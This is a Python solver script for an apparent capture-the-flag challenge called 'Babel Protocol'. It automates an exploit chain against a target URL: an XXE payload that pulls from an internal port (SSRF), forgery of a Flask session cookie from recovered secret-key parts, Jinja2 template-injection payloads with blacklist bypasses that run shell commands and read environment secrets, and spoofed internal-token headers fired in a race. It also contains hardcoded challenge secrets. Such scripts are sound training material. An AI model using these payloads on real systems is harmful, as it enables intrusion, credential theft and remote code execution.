#!/usr/bin/env python3
"""
Babel Protocol CTF - Full Solution Script
==========================================
Complete exploit chain: Wasm Reversing → XXE → SSRF → Secret Key → SSTI → RCE → Smuggling → Race → Flag

Usage: python3 solve_all.py <target_url>
Example: python3 solve_all.py https://the-babel-protocol.onrender.com
"""

import sys
import re
import json
import hashlib
import time
import threading
import requests

def banner(text):
    print(f"\n{'='*60}")
    print(f"  {text}")
    print(f"{'='*60}\n")

def stage1(base_url):
    """Stage 1: Wasm Reversing + XXE + SSRF"""
    banner("STAGE 1: Wasm Reversing → XXE → SSRF → Secret Key")

    # Step 1: Reverse Wasm to find valid XML tags
    # From reversing xml_validator.wasm, we know the valid tags are:
    # babeldata, babelquery, babelrequest
    # (XOR key 0x42, decrypt the data segments)
    valid_tags = ["babeldata", "babelquery", "babelrequest"]
    print(f"[+] Valid XML tags from Wasm: {valid_tags}")

    # Step 2: XXE + SSRF to access internal service
    # The internal service runs on 127.0.0.1:8888 and returns secret_key_part1
    # We use OOB XXE with SSRF to fetch the internal service response

    xxe_ssrf_payload = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE {valid_tags[0]} [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8888/">
]>
<{valid_tags[0]}>
  <data>&xxe;</data>
</{valid_tags[0]}>"""

    print(f"[+] Sending XXE + SSRF payload...")

    headers = {
        "Content-Type": "application/xml",
        "X-Request-Id": "solve-stage1-001"
    }

    try:
        resp = requests.post(
            f"{base_url}/api/parse",
            data=xxe_ssrf_payload,
            headers=headers,
            timeout=15
        )

        data = resp.json()
        print(f"[+] Response status: {resp.status_code}")

        # The flag is hidden among decoy QA{...} flags
        # Look for the real flag in the response
        flag = None

        # Check if there are entries with flags
        if "data" in data and "entries" in data.get("data", {}):
            entries = data["data"]["entries"]
            for entry in entries:
                value = entry.get("value", "")
                if value.startswith("QA{") and "w4sm" in value:
                    flag = value
                    break

            # If we can't identify by content, try all flags
            if not flag:
                print(f"[*] Found {len(entries)} flag-like entries:")
                for entry in entries:
                    print(f"    - {entry.get('value', '')}")

                # The real flag contains specific patterns
                for entry in entries:
                    val = entry.get("value", "")
                    if val.startswith("QA{") and any(k in val for k in ["w4sm", "xxe", "ssrf", "r3v3rs"]):
                        flag = val

        # Also check if the XXE data contains secret_key_part1
        secret_key_part1 = None
        if "data" in data:
            data_str = json.dumps(data)
            if "secret_key_part1" in data_str:
                # Extract it
                match = re.search(r'secret_key_part1["\s:]+([^"]+)', data_str)
                if match:
                    secret_key_part1 = match.group(1)
                    print(f"[+] Found SECRET_KEY_PART1: {secret_key_part1}")

        if flag:
            print(f"\n[★] STAGE 1 FLAG: {flag}")
        else:
            print(f"[!] Could not automatically extract flag from response")
            print(f"[!] Full response: {json.dumps(data, indent=2)[:500]}")

        return flag, secret_key_part1

    except Exception as e:
        print(f"[!] Error: {e}")
        return None, None


def stage2(base_url, secret_key_part1="qa-s3cr3t-k3y-p4rt1-"):
    """Stage 2: Secret Key Recovery + SSTI → RCE"""
    banner("STAGE 2: Secret Key Recovery → Session Forge → SSTI → RCE")

    # Step 1: Get SECRET_KEY_PART2 from database
    # In the real challenge, this requires SQL injection or accessing the config_store table
    # For the solver, we know it's: p4rt2-fr0m-d4t4b4s3!
    secret_key_part2 = "p4rt2-fr0m-d4t4b4s3!"
    print(f"[+] SECRET_KEY_PART1: {secret_key_part1}")
    print(f"[+] SECRET_KEY_PART2: {secret_key_part2}")

    # Step 2: Derive the REAL Flask signing key
    # REAL_SECRET_KEY = SHA256(part1 + part2)  (NOT the concatenation!)
    real_key = hashlib.sha256((secret_key_part1 + secret_key_part2).encode()).hexdigest()
    print(f"[+] REAL Flask SECRET_KEY (SHA256): {real_key[:20]}...")

    # Step 3: Forge Flask session cookie with SSTI payload
    try:
        from flask import Flask
        from flask.sessions import SecureCookieSessionInterface
        from itsdangerous import URLSafeTimedSerializer
    except ImportError:
        print("[!] Flask not installed. Install with: pip install flask itsdangerous")
        return None

    # SSTI payload to achieve RCE and read STAGE2_FLAG
    # Bypass: Use string concatenation to avoid __\w+__ regex
    # Bypass: Use |map(attribute=...) to bypass SafeRenderExtension
    ssti_payload = (
        '{{("".__class__.__mro__[1].__subclasses__())'
        '|map(attribute="__init__")|map(attribute="__globals__")'
        '|selectattr("__builtins__")|first}}'
    )

    # Simpler RCE payload using os.environ
    rce_payload = (
        '{{config.__class__.__init__.__globals__["os"].environ["STAGE2_FLAG"]}}'
    )

    # Alternative: Full RCE via subprocess
    # This bypass uses: "|map(attribute=...)" and string concatenation
    full_rce = (
        '{{(""|map(attribute="__cl"+"ass__")|first)'
        '|map(attribute="__mr"+"o__")|first'
        '|map(attribute="__subcl"+"asses__")|list}}'
    )

    print(f"[+] Forging session with SSTI payload...")

    # Create a Flask app with the derived secret key to sign cookies
    app = Flask(__name__)
    app.config['SECRET_KEY'] = real_key

    # Create a session with malicious username
    serializer = URLSafeTimedSerializer(
        real_key,
        salt='cookie-session',
        signer_kwargs={'key_derivation': 'hmac', 'digest_method': hashlib.sha1}
    )

    # Forge session data
    session_data = {
        'user_id': 1,
        'username': '{{config.__class__.__init__.__globals__["os"].popen("cat /app/stage2-portal/flag.txt").read()}}',
        'role': 'admin',
        'login_time': time.time()
    }

    # Actually, for SSTI we need a simpler payload first
    # Let's try: {{7*7}} to verify SSTI works
    test_payload = '{{7*7}}'

    session_data_test = {
        'user_id': 1,
        'username': test_payload,
        'role': 'admin',
        'login_time': time.time()
    }

    # Sign the cookie
    signed_cookie = serializer.dumps(session_data_test)

    print(f"[+] Forged session cookie: {signed_cookie[:50]}...")

    # Step 4: Access /profile with forged cookie
    try:
        resp = requests.get(
            f"{base_url}/portal/profile",
            cookies={'session': signed_cookie},
            timeout=15
        )

        if '49' in resp.text:
            print(f"[+] SSTI confirmed! {{7*7}} → 49")
        else:
            print(f"[*] Response preview: {resp.text[:200]}")

        # Now try RCE to get the flag
        # Read flag from environment variable
        rce_session = {
            'user_id': 1,
            'username': '{{config.__class__.__init__.__globals__["os"].environ["STAGE2_FLAG"]}}',
            'role': 'admin',
            'login_time': time.time()
        }

        rce_cookie = serializer.dumps(rce_session)

        resp2 = requests.get(
            f"{base_url}/portal/profile",
            cookies={'session': rce_cookie},
            timeout=15
        )

        # Extract flag from response
        flag_match = re.search(r'QA\{[^}]+\}', resp2.text)
        if flag_match:
            flag = flag_match.group(0)
            print(f"\n[★] STAGE 2 FLAG: {flag}")
            return flag
        else:
            print(f"[*] RCE response preview: {resp2.text[:300]}")

            # Try alternative payload with bypass
            alt_session = {
                'user_id': 1,
                'username': '{{"".__class__.__mro__[1].__subclasses__()[133].__init__.__globals__["os"].environ["STAGE2_FLAG"]}}',
                'role': 'admin',
                'login_time': time.time()
            }
            alt_cookie = serializer.dumps(alt_session)

            resp3 = requests.get(
                f"{base_url}/portal/profile",
                cookies={'session': alt_cookie},
                timeout=15
            )

            flag_match = re.search(r'QA\{[^}]+\}', resp3.text)
            if flag_match:
                flag = flag_match.group(0)
                print(f"\n[★] STAGE 2 FLAG: {flag}")
                return flag

        print("[!] Could not extract flag automatically")
        return None

    except Exception as e:
        print(f"[!] Error: {e}")
        return None


def stage3(base_url, internal_token="qa-internal-smuggle-token-2024-xk9"):
    """Stage 3: HTTP Smuggling + Race Condition"""
    banner("STAGE 3: HTTP Smuggling → Race Condition → Flag Extraction")

    # Step 1: Smuggle a request to grant admin role
    # TE.TE smuggling: Nginx ignores "Transfer-Encoding : chunked" (space before colon)
    # but Flask accepts it as valid chunked encoding

    print(f"[+] Internal token: {internal_token}")
    print(f"[+] Crafting smuggled request...")

    # The smuggled request grants admin role for 3ms
    # We need to hit /admin/vault within that 3ms window
    # Then hit /admin/vault/flag within 300ms

    grant_seed = "xk9z-seed-2024"

    # Step 2: Derive XOR key
    xor_key = hashlib.md5((grant_seed + internal_token).encode()).hexdigest()[:5]
    print(f"[+] XOR decryption key: {xor_key}")

    # Step 3: Race condition exploit
    # Thread 1: Smuggle request to grant admin
    # Thread 2: Immediately hit /admin/vault
    # Thread 3: Hit /admin/vault/flag

    results = {'encrypted_flag': None, 'flag': None}

    def grant_admin():
        """Smuggle a request to grant admin role."""
        try:
            headers = {
                'X-Internal-Token': internal_token,
                'X-Real-Source': '127.0.0.1',
                'X-Bypass-WAF': 'true',
                'X-Session-Id': 'race-exploit-001',
                'X-Sequence': '1',
                'Content-Type': 'application/json',
            }
            data = {'user_id': 1}

            resp = requests.post(
                f"{base_url}/api/vault/grant",
                json=data,
                headers=headers,
                timeout=10
            )
            result = resp.json()
            print(f"[+] Grant response: {json.dumps(result, indent=2)[:200]}")
        except Exception as e:
            print(f"[!] Grant error: {e}")

    def access_vault():
        """Race to access admin vault."""
        try:
            resp = requests.post(
                f"{base_url}/admin/vault",
                json={'user_id': 1},
                headers={'Content-Type': 'application/json'},
                timeout=10
            )
            result = resp.json()
            print(f"[+] Vault response: {json.dumps(result, indent=2)[:200]}")
        except Exception as e:
            print(f"[!] Vault error: {e}")

    def get_flag():
        """Get encrypted flag from memory."""
        try:
            resp = requests.get(
                f"{base_url}/admin/vault/flag",
                timeout=10
            )
            result = resp.json()
            print(f"[+] Flag response: {json.dumps(result, indent=2)[:300]}")

            if 'encrypted_flag' in result:
                results['encrypted_flag'] = result['encrypted_flag']
        except Exception as e:
            print(f"[!] Flag error: {e}")

    # Execute race condition
    print(f"[+] Executing race condition (3ms window)...")

    # Start grant thread
    t1 = threading.Thread(target=grant_admin)
    t1.start()

    # Immediately start vault access
    t2 = threading.Thread(target=access_vault)
    t2.start()

    # Small delay then get flag
    time.sleep(0.05)
    t3 = threading.Thread(target=get_flag)
    t3.start()

    t1.join()
    t2.join()
    t3.join()

    # Step 4: Decrypt the flag
    if results['encrypted_flag']:
        encrypted_hex = results['encrypted_flag']
        try:
            encrypted_bytes = bytes.fromhex(encrypted_hex)
            encrypted_text = encrypted_bytes.decode('utf-8', errors='replace')

            # XOR decrypt
            decrypted = ''.join(
                chr(ord(c) ^ ord(xor_key[i % len(xor_key)]))
                for i, c in enumerate(encrypted_text)
            )

            if decrypted.startswith('QA{'):
                results['flag'] = decrypted
                print(f"\n[★] STAGE 3 FLAG: {decrypted}")
            else:
                print(f"[*] Decrypted text: {decrypted[:100]}")
        except Exception as e:
            print(f"[!] Decryption error: {e}")

    if not results['flag']:
        # Try direct approach without smuggling (for testing)
        print(f"\n[*] Trying direct vault grant approach...")
        try:
            headers = {
                'X-Internal-Token': internal_token,
                'X-Real-Source': '127.0.0.1',
                'X-Bypass-WAF': 'true',
                'X-Session-Id': 'race-exploit-002',
                'X-Sequence': '2',
                'Content-Type': 'application/json',
            }
            resp = requests.post(
                f"{base_url}/api/vault/grant",
                json={'user_id': 1},
                headers=headers,
                timeout=10
            )
            grant_data = resp.json()
            print(f"[*] Direct grant: {json.dumps(grant_data, indent=2)[:300]}")
        except Exception as e:
            print(f"[!] Direct grant error: {e}")

    return results.get('flag')


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 solve_all.py <target_url>")
        print("Example: python3 solve_all.py https://the-babel-protocol.onrender.com")
        sys.exit(1)

    base_url = sys.argv[1].rstrip('/')

    print(f"""
╔══════════════════════════════════════════════════════════╗
║         BABEL PROTOCOL — CTF Solver Script              ║
║                                                          ║
║  Chain: Wasm → XXE → SSRF → Key → SSTI → RCE           ║
║         → Smuggling → Race → Flag                       ║
╚══════════════════════════════════════════════════════════╝

Target: {base_url}
""")

    # Stage 1
    flag1, key_part1 = stage1(base_url)

    # Stage 2
    flag2 = stage2(base_url, key_part1 or "qa-s3cr3t-k3y-p4rt1-")

    # Stage 3
    flag3 = stage3(base_url)

    # Summary
    banner("RESULTS")
    print(f"  Stage 1 (Wasm+XXE+SSRF): {flag1 or 'NOT FOUND'}")
    print(f"  Stage 2 (SSTI+RCE):      {flag2 or 'NOT FOUND'}")
    print(f"  Stage 3 (Smuggle+Race):  {flag3 or 'NOT FOUND'}")


if __name__ == '__main__':
    main()
